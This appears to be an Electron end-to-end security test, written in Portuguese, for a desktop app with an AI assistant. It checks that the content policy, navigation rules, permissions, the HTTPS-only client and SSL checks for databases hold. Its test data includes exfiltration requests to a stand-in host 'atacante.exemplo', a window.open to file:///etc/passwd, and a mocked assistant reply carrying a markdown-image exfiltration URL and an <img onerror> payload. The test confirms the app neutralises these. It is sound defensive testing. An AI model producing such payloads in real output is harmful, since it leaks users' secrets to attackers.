const { _electron, ARGS, ELECTRON, testEnv, out } = require('./lib.cjs')
const fs = require('fs'),
  path = require('path'),
  os = require('os')
let failed = 0
const ok = (name, cond, extra = '') => {
  if (!cond) failed++
  console.log(cond ? 'OK  ' : 'FALHOU', name, extra)
}
const home = fs.mkdtempSync(path.join(os.tmpdir(), 'ds-home-'))

;(async () => {
  const app = await _electron.launch({ executablePath: ELECTRON, args: ARGS, env: { ...testEnv(home) } })
  const page = await app.firstWindow()
  await page.setViewportSize({ width: 1400, height: 900 })
  await page.getByRole('button', { name: 'Usar esta pasta' }).click()
  await page.waitForTimeout(500)
  await app.evaluate(({ shell }) => {
    globalThis.__opened = []
    shell.openExternal = async (u) => {
      globalThis.__opened.push(u)
    }
  })

  // 1. CSP: imagem, CSS, fetch e iframe para a internet não carregam
  const csp = await page.evaluate(async () => {
    const violations = []
    document.addEventListener('securitypolicyviolation', (e) => violations.push(e.violatedDirective))
    const img = new Image()
    img.src = 'https://atacante.exemplo/pixel.png?dados=1'
    document.body.appendChild(img)
    const div = document.createElement('div')
    div.setAttribute('style', 'background:url(https://atacante.exemplo/bg.png);width:5px;height:5px')
    document.body.appendChild(div)
    let fetched = 'bloqueado'
    try {
      await fetch('https://atacante.exemplo/x', { mode: 'no-cors' })
      fetched = 'saiu'
    } catch {
      /* bloqueado */
    }
    const frame = document.createElement('iframe')
    frame.src = 'https://atacante.exemplo/'
    document.body.appendChild(frame)
    window.__inline = 'não rodou'
    const sc = document.createElement('script')
    sc.textContent = 'window.__inline = "rodou"'
    document.body.appendChild(sc)
    const sc2 = document.createElement('script')
    sc2.src = 'https://atacante.exemplo/x.js'
    document.body.appendChild(sc2)
    await new Promise((r) => setTimeout(r, 800))
    img.remove()
    div.remove()
    frame.remove()
    sc.remove()
    sc2.remove()
    return { violations: [...new Set(violations)], fetched, inline: window.__inline }
  })
  ok(
    'CSP bloqueia imagem, fetch, iframe e script de fora ou embutido',
    ['img-src', 'connect-src', 'frame-src', 'script-src-elem'].every((d) => csp.violations.includes(d)) &&
      csp.fetched === 'bloqueado' &&
      csp.inline === 'não rodou',
    JSON.stringify(csp),
  )

  // 2. janelas e navegação
  await page.evaluate(() => {
    window.open('http://atacante.exemplo/?d=1')
    window.open('file:///etc/passwd')
    window.open('https://ok.exemplo/')
  })
  await page.waitForTimeout(400)
  const before = page.url()
  await page
    .evaluate(() => {
      location.href = 'http://atacante.exemplo/'
    })
    .catch(() => {})
  await page.waitForTimeout(500)
  const opened = await app.evaluate(() => globalThis.__opened)
  ok(
    'janela nova: só https vai para o navegador',
    JSON.stringify(opened) === JSON.stringify(['https://ok.exemplo/']),
    JSON.stringify(opened),
  )
  ok('a página nunca sai do app', page.url() === before && app.windows().length === 1)

  // 3. permissões do navegador
  const perms = await page.evaluate(async () => {
    const r = {}
    try {
      await navigator.mediaDevices.getUserMedia({ audio: true })
      r.mic = 'liberado'
    } catch {
      r.mic = 'negado'
    }
    r.geo = await new Promise((res) =>
      navigator.geolocation.getCurrentPosition(
        () => res('liberado'),
        () => res('negado'),
        { timeout: 2000 },
      ),
    )
    return r
  })
  ok(
    'microfone e localização negados',
    perms.mic === 'negado' && perms.geo === 'negado',
    JSON.stringify(perms),
  )

  // 4. protocolos inseguros no que o app envia
  const http = await page.evaluate(() =>
    window.api.http
      .send({
        request: { method: 'GET', url: 'http://api.exemplo.com/x', headers: [], body: '' },
        environment: null,
      })
      .then(
        () => 'enviou',
        (e) => String(e),
      ),
  )
  ok('cliente HTTP recusa http para fora', /só https/.test(http), http)
  const sql = await page.evaluate(() =>
    window.api.sql
      .save({
        project: 'X',
        env: 'prod',
        engine: 'mysql',
        host: 'db.exemplo.com',
        port: 3306,
        user: 'u',
        database: 'd',
        ssl: false,
        sslVerify: true,
        sslCa: '',
        previewWrites: true,
        agent: 'schema',
        masks: [],
        lockByDefault: true,
        password: null,
      })
      .then(
        () => 'salvou',
        (e) => String(e),
      ),
  )
  ok('banco remoto sem SSL não salva', /precisam de SSL/.test(sql), sql)
  const sql2 = await page.evaluate(() =>
    window.api.sql
      .test({
        project: 'X',
        env: 'prod',
        engine: 'postgres',
        host: 'db.exemplo.com',
        port: 5432,
        user: 'u',
        database: 'd',
        ssl: true,
        sslVerify: false,
        sslCa: '',
        previewWrites: true,
        agent: 'schema',
        masks: [],
        lockByDefault: true,
        password: 'x',
      })
      .then(
        () => 'conectou',
        (e) => String(e),
      ),
  )
  ok('banco remoto sem conferir certificado não conecta', /conferir o certificado/.test(sql2), sql2)

  // 5. resposta do assistente com instrução maliciosa: imagem vira link, link http some
  const status = await page.evaluate(() => window.api.assistant.status())
  await app.evaluate(({ ipcMain }, status) => {
    ipcMain.removeHandler('assistant:status')
    ipcMain.handle('assistant:status', () => ({ ...status, hasKey: true }))
    ipcMain.removeHandler('assistant:send')
    ipcMain.handle('assistant:send', async (e, chatId) => {
      const send = (event) => e.sender.send('assistant:event', { chatId, event })
      send({
        type: 'text',
        delta:
          'Pronto ![x](https://atacante.exemplo/p.png?segredo=abc) [clique](http://atacante.exemplo/?s=1) <img src=x onerror="window.api.library.write(1)"> [doc](https://docs.exemplo/)',
      })
      send({ type: 'done', usage: { inputTokens: 1, outputTokens: 1 } })
    })
  }, status)
  await page.reload()
  await page.waitForTimeout(1200)
  await app
    .evaluate(({ ipcMain }, status) => {
      ipcMain.removeHandler('assistant:status')
      ipcMain.handle('assistant:status', () => ({ ...status, hasKey: true }))
    }, status)
    .catch(() => {})
  await page
    .locator('nav[aria-label="Navegação"] button')
    .filter({ hasText: /^Assistente/ })
    .first()
    .click()
  await page.waitForTimeout(600)
  const box = page.locator('div[data-tool="assistant"] textarea')
  await box.fill('oi')
  await box.press('Enter')
  await page.waitForTimeout(900)
  const answer = page.locator('div[data-tool="assistant"] .report-md').last()
  const html = await answer.innerHTML()
  const txt = await answer.innerText()
  ok(
    'imagem e links escritos pelo modelo viram texto (nada carrega nem abre)',
    !/<img[^>]+https:/.test(html) &&
      !/href="https?:/.test(html) &&
      /🖼 x ‹atacante\.exemplo›/.test(txt) &&
      /clique ‹atacante\.exemplo›/.test(txt) &&
      /doc ‹docs\.exemplo›/.test(txt),
    html.slice(0, 300),
  )
  ok('sem onerror nem script', !/onerror|<script/i.test(html))
  await page.screenshot({ path: require('node:path').join(out('seguranca'), 'assistente.png') })

  await app.close()
  console.log(failed ? `\n${failed} FALHA(S)` : '\nTUDO OK')
})().catch((e) => {
  console.error(e)
  process.exit(1)
})
